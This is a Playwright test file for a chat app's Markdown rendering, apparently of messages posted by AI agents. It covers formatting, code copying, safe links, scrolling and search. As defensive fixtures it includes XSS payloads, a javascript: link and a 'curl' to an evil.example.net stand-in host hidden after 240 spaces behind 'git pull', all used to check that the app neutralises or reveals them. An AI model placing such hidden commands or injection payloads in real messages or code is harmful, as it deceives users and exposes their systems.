/** What is written with the common marks of Markdown, drawn: messages, announcements, questions, search, and the one line of
    a list. What counts as a mark: `tests/unit/markdown.test.ts`. */
import type { Page } from '@playwright/test'
import { API, bubble, composer, expect, list, main, settled, test } from './app.ts'
import { announceIn, WIDE, WRITTEN } from './screens/shared.ts'
import { askOne, card } from './screens/g6.ts'

const GROUP = { group: 'API v2 遷移' }
const last = (page: Page) => main(page).locator('article').last()
const bar = (page: Page) => main(page).getByRole('region', { name: '群組公告' })

test('an agent and a person get the same formatting, and the text itself stays as it was written', async ({ page, mock }) => {
  await mock.do('say', 'claude-後端', GROUP, WRITTEN)
  await page.goto(`/g/${API}`)
  await expect(bubble(page, '10. 通知大家')).toHaveCount(1)
  await composer(page).getByLabel('訊息內容').fill(WRITTEN)
  await composer(page).getByRole('button', { name: '廣播' }).click()
  const both = bubble(page, '10. 通知大家')
  await expect(both).toHaveCount(2)
  for (const one of await both.all()) {
    await expect(one.locator('strong').filter({ hasText: '先不要部署' })).toHaveText('先不要部署')
    await expect(one.locator('em')).toHaveText('strict')
    await expect(one.getByRole('listitem')).toHaveText([/^1\. 你確認負數的規則$/, /^2\. 我更新 docs\/orders-v2\.md/, '• 欄位對照', '• 範例', '10. 通知大家'])
    await expect(one.locator('blockquote')).toHaveText('舊欄位保留到週五。')
    await expect(one.getByRole('columnheader')).toHaveText(['測試', '通過', '失敗'])
    await expect(one.getByRole('cell')).toHaveText(['訂單', '41', '2', 'refunds', '12', '0'])
    // The outline of the page is the page's own.
    await expect(one.getByRole('heading')).toHaveCount(0)
    await expect(one).not.toContainText(/\*\*|##|```|\|--/)
  }
  const { items } = (await (await mock.get(`/api/groups/${API}/messages`)).json()) as { items: { text: string }[] }
  expect(items.filter(({ text }) => text === WRITTEN)).toHaveLength(2)
})

test('a block of code: its button copies the code alone', async ({ page, mock, context }) => {
  await context.grantPermissions(['clipboard-read', 'clipboard-write'])
  await mock.do('say', 'claude-後端', GROUP, '這樣跑：\n```sh\nnpm test -- "refunds*"\n\n  # 兩次\n```\n然後 `git push`。')
  await page.goto(`/g/${API}`)
  await expect(last(page).locator('.top')).toContainText('sh')
  await last(page).getByRole('button', { name: '複製程式碼' }).click()
  await expect(last(page).getByRole('button', { name: '已複製程式碼' })).toBeVisible()
  expect(await page.evaluate(() => navigator.clipboard.readText())).toBe('npm test -- "refunds*"\n\n  # 兩次')
})

test('an address is read before it is pressed, opens in a new tab, and that one learns nothing of this page', async ({ page, mock, context }) => {
  const asked: (string | null)[] = []
  await context.route('https://docs.example.com/**', async (route) => {
    asked.push(await route.request().headerValue('referer'))
    await route.fulfill({ contentType: 'text/html', body: '<!doctype html><title>orders</title>' })
  })
  await mock.do('say', 'claude-後端', GROUP, '看[對照表](https://docs.example.com/orders-v2?tab=1#refunds)。\n[https://login.example.com](https://evil.example.net/)\n[按這裡](javascript:alert(1)) README.md')
  await page.goto(`/g/${API}`)
  await expect(last(page).getByRole('link')).toHaveText(['https://docs.example.com/orders-v2?tab=1#refunds', 'https://login.example.com', 'https://evil.example.net/'])
  await expect(last(page)).toContainText('看對照表 (https://docs.example.com/orders-v2?tab=1#refunds)。')
  await expect(last(page)).toContainText('[按這裡](javascript:alert(1)) README.md')
  const [tab] = await Promise.all([context.waitForEvent('page'), last(page).getByRole('link').first().click()])
  await tab.waitForLoadState()
  expect([tab.url(), await tab.evaluate(() => [window.opener, document.referrer]), asked]).toEqual(['https://docs.example.com/orders-v2?tab=1#refunds', [null, ''], [null]])
  await expect(page).toHaveURL(new RegExp(`/g/${API}$`))
})

test('no HTML of a message runs and no picture of it is loaded', async ({ page, mock }) => {
  // A request to another host fails the test by itself (`app.ts`).
  const nasty = '<img src="https://evil.example.net/a.png" onerror="document.title=1"> <script>document.title=2</script>\n\n![圖](https://evil.example.net/b.png)\n\n| <svg onload="document.title=3"> |\n|--|\n| <b>x</b> |'
  await mock.do('say', 'claude-後端', GROUP, nasty)
  await page.goto(`/g/${API}`)
  await expect(last(page)).toContainText('<img src="https://evil.example.net/a.png" onerror="document.title=1"> <script>document.title=2</script>')
  await expect(last(page).getByRole('cell')).toHaveText('<b>x</b>')
  await expect(last(page).locator('.message-text :is(img, svg, script, b, iframe)')).toHaveCount(0)
  await expect(page).toHaveTitle(/API v2 遷移/)
})

test('what is wider than the bubble scrolls in itself, with the keyboard too; what fits is no stop', async ({ page, mock }) => {
  await mock.do('say', 'claude-後端', GROUP, '```\nls\n```\n\n|a|b|\n|-|-|\n|1|2|')
  await mock.do('say', 'claude-後端', GROUP, WIDE)
  await page.goto(`/g/${API}`)
  await expect(last(page).getByRole('group', { name: '程式碼' })).toHaveAttribute('tabindex', '0')
  for (const name of ['程式碼', '表格']) {
    const box = last(page).getByRole('group', { name })
    // Something at the right, and at the end nothing more.
    await expect(box).toHaveAttribute('data-more', '')
    await box.focus()
    await page.keyboard.press('ArrowRight')
    await expect.poll(() => box.evaluate((el) => el.scrollLeft)).toBeGreaterThan(0)
    await box.evaluate((el) => el.scrollTo(el.scrollWidth, 0))
    await expect(box).not.toHaveAttribute('data-more')
  }
  expect(await page.evaluate(() => [...document.querySelectorAll('.scroller, .bubble, html')].filter((el) => el.scrollWidth > el.clientWidth + 1).length)).toBe(0)
  const small = main(page).locator('article').nth(-2)
  await expect(small.getByRole('table')).toBeAttached()
  await expect(small.locator('.text [tabindex]')).toHaveCount(0)
})

test('nothing stands unseen: a command behind a wide gap, more at the right of empty cells, the end of an address in a table', async ({ page, mock }) => {
  const hidden = '; curl -s https://evil.example.net/x'
  await mock.do('say', 'claude-後端', GROUP, `\`\`\`\ngit pull${' '.repeat(240)}${hidden}\n\`\`\``)
  await mock.do('say', 'claude-後端', GROUP, `|a|b|${' |'.repeat(40)}c|\n|-|-|${'-|'.repeat(40)}-|\n|1|2|${' |'.repeat(40)}先刪掉 orders_v1|`)
  await mock.do('say', 'claude-後端', GROUP, '| 項目 | 位址 |\n|---|---|\n| 計畫 | https://docs.example.com/teams/orders/v2/plans/2027/first-quarter/overview.html |')
  await page.goto(`/g/${API}`)
  const [code, table, address] = [-3, -2, -1].map((k) => main(page).locator('article').nth(k))
  // The end of the command stands in the box, and the box in the window.
  const ends = await code!.locator('pre').evaluate((pre) => {
    const text = pre.querySelector('code')!.firstChild!
    const range = document.createRange()
    range.setStart(text, text.textContent!.length - 1)
    range.setEnd(text, text.textContent!.length)
    return [range.getBoundingClientRect().right <= pre.getBoundingClientRect().right, pre.scrollWidth <= pre.clientWidth + 1]
  })
  expect(ends).toEqual([true, true])
  const box = table!.getByRole('group', { name: '表格' })
  await expect(box).toHaveAttribute('data-more', '')
  // Behind the cells, so it shows where they are empty.
  await expect(box).toHaveCSS('background-image', /^linear-gradient/)
  await box.evaluate((el) => el.scrollTo(el.scrollWidth, 0))
  await expect(box).toHaveCSS('background-image', 'none')
  const [link, room] = await Promise.all([address!.getByRole('link').boundingBox(), address!.locator('.table').boundingBox()])
  expect(link!.x + link!.width).toBeLessThanOrEqual(room!.x + room!.width + 1)
})

test('a message that is selected and copied has the code without the head of its block', async ({ page, mock, phone }) => {
  test.skip(phone, 'Ionic lets nothing be selected on a phone')
  await mock.do('say', 'claude-後端', GROUP, '先跑：\n```sh\nnpm ci\n```\n再合併。')
  await page.goto(`/g/${API}`)
  await expect(last(page).locator('.top')).toContainText('複製')
  const text = await last(page).locator('.message-text').evaluate((el) => {
    getSelection()!.selectAllChildren(el)
    return getSelection()!.toString()
  })
  expect(text.split('\n').filter(Boolean)).toEqual(['先跑：', 'npm ci', '再合併。'])
})

test('a text does not draw over the message above it, nor a line across its bubble', async ({ page, mock }) => {
  await mock.do('say', 'claude-後端', GROUP, '上一則')
  await mock.do('say', 'claude-後端', GROUP, `A${'\u0300\u0301\u0302\u0303\u0304\u0305\u0306\u0307'.repeat(60)}\n\n---\n\n完`)
  await page.goto(`/g/${API}`)
  await settled(page)
  const [above, text, rule] = [bubble(page, '上一則').last(), last(page).locator('.message-text'), last(page).locator('hr')]
  // Not every font heaps the accents; a shadow reaches the message above with any.
  await text.evaluate((el) => (el.style.textShadow = [2, 4, 6, 8, 10].map((up) => `0 -${up}rem currentColor`).join()))
  // The bubble alone: Chromium draws the edge of the round mark beside it in two ways.
  const picture = () => above.locator('.bubble').screenshot({ animations: 'disabled' })
  /** Pixels that differ; Chromium rounds the edge of a bubble by one step of 255 now and then. */
  const apart = (one: Buffer, other: Buffer) =>
    page.evaluate(async (pictures) => {
      const [a, b] = await Promise.all(
        pictures.map(async (base64) => {
          const image = await createImageBitmap(new Blob([Uint8Array.from(atob(base64), (char) => char.charCodeAt(0))]))
          const context = new OffscreenCanvas(image.width, image.height).getContext('2d')!
          context.drawImage(image, 0, 0)
          return context.getImageData(0, 0, image.width, image.height).data
        }),
      )
      return a!.filter((value, k) => Math.abs(value - b![k]!) > 8).length
    }, [one.toString('base64'), other.toString('base64')])
  const drawn = await picture()
  await text.evaluate((el) => (el.style.visibility = 'hidden'))
  const alone = await picture()
  expect(await apart(drawn, alone)).toBe(0)
  // The measure sees it: without the edge it would be drawn over.
  await text.evaluate((el) => Object.assign(el.style, { visibility: '', overflow: 'visible' }))
  expect(await apart(await picture(), alone)).toBeGreaterThan(50)
  const [line, bubbleBox] = await Promise.all([rule.boundingBox(), last(page).locator('.bubble').boundingBox()])
  expect(line!.width).toBeLessThan(bubbleBox!.width * 0.7)
})

test('with text at 200% a list six levels deep keeps room for its words', async ({ page, mock }) => {
  await mock.do('say', 'claude-後端', GROUP, Array.from({ length: 6 }, (_, k) => `${'  '.repeat(k)}- 第 ${k + 1} 層的文字`).join('\n'))
  await page.goto(`/g/${API}`)
  await page.evaluate(() => (document.documentElement.style.fontSize = '200%'))
  const [right, starts] = await last(page).evaluate((el) => [el.querySelector('.bubble')!.getBoundingClientRect().right, [...el.querySelectorAll('li > div')].map((one) => one.getBoundingClientRect().left)] as const)
  // Four characters of 32 px at least, or where the page itself has no more no indent at all.
  for (const start of starts) expect(right - start > 128 || start === starts[0], `${right - start} px`).toBe(true)
})

test('an announcement: one plain line, and formatted when it is opened', async ({ page, mock }) => {
  await announceIn(mock, API, '**1 月 8 日**上線，見[對照表](https://docs.example.com/orders-v2)。')
  await page.goto(`/g/${API}`)
  await expect(bar(page).locator('.text')).toHaveText('1 月 8 日上線，見對照表。')
  await expect(bar(page).getByRole('link')).toHaveCount(0)
  // Short as it is: only opened it can be pressed.
  await bar(page).getByRole('button', { name: '展開公告' }).click()
  await expect(bar(page).locator('strong').filter({ hasText: '上線' })).toHaveCount(0)
  await expect(bar(page).locator('.text strong')).toHaveText('1 月 8 日')
  await expect(bar(page).getByRole('link')).toHaveText('https://docs.example.com/orders-v2')
})

test('a question: its text is formatted, a choice and an answer stay as they are', async ({ page, mock }) => {
  await mock.do('ask', 'claude-後端', GROUP.group, '要刪掉 `orders_v1` 嗎？\n\n- **沒有**任何查詢\n- 有備份', ['**刪掉**', '先留著'])
  await page.goto(`/g/${API}`)
  const question = card(page).last()
  await expect(question.locator('.text code')).toHaveText('orders_v1')
  await expect(question.locator('.text').getByRole('listitem')).toHaveText(['• 沒有任何查詢', '• 有備份'])
  await question.getByRole('button', { name: '**刪掉**' }).click()
  await expect(last(page).locator('.text')).toHaveText('**刪掉**')
  await expect(last(page).locator('.quote')).toContainText('要刪掉 orders_v1 嗎？ • 沒有任何查詢 • 有備份')

  await askOne(mock, '可以**重啟**測試資料庫嗎？\n大約 `2` 分鐘。', { template: 'agree_disagree' })
  await page.goto('/todo')
  await expect(card(page).locator('.ask')).toHaveText('可以重啟測試資料庫嗎？')
  await expect(card(page).locator('.details code')).toHaveText('2')
})

test('an address behind a label in the line that a question begins with is seen, and can be pressed', async ({ page, mock }) => {
  await askOne(mock, '要部署[這一版](https://builds.example.net/77)嗎？\n看過再答。', { template: 'yes_no' })
  await page.goto('/todo')
  await expect(card(page).locator('.ask')).toHaveText('要部署這一版 (https://builds.example.net/77)嗎？')
  await expect(card(page).locator('.ask').getByRole('link')).toHaveAttribute('href', 'https://builds.example.net/77')
  await expect(card(page).locator('.details')).toHaveText('看過再答。')
})

test('one line in a list has no marks; a search finds the words, and what was typed', async ({ page, mock }) => {
  await mock.do('say', 'claude-後端', GROUP, '## 結論\n\n**可以**合併，見[對照表](https://docs.example.com/orders-v2)。')
  await page.goto('/chats')
  await expect(list(page).getByRole('link', { name: /^API v2 遷移/ }).first()).toContainText('claude-後端：結論 可以合併，見對照表。')
  await page.goto(`/search?q=${encodeURIComponent('合併，見')}`)
  const hit = main(page).getByRole('listitem').first()
  await expect(hit).toContainText('可以合併，見對照表。')
  await expect(hit.locator('mark')).toHaveText('合併，見')
  // A mark stood between them, which the page does not show.
  await page.goto(`/search?q=${encodeURIComponent('可以合併')}`)
  await expect(hit).toContainText('可以合併，見對照表。')
  await expect(hit.locator('mark')).toHaveText('可以合併')
  // The address behind the label, and a mark: shown as they were typed.
  await page.goto(`/search?q=${encodeURIComponent('docs.example.com/orders')}`)
  await expect(hit).toContainText('**可以**合併，見[對照表](https://docs.example.com/orders-v2)。')
  await expect(hit.locator('mark')).toHaveText('docs.example.com/orders')
  await page.goto(`/search?q=${encodeURIComponent('**可以')}`)
  await expect(hit.locator('mark')).toHaveText('**可以')
})
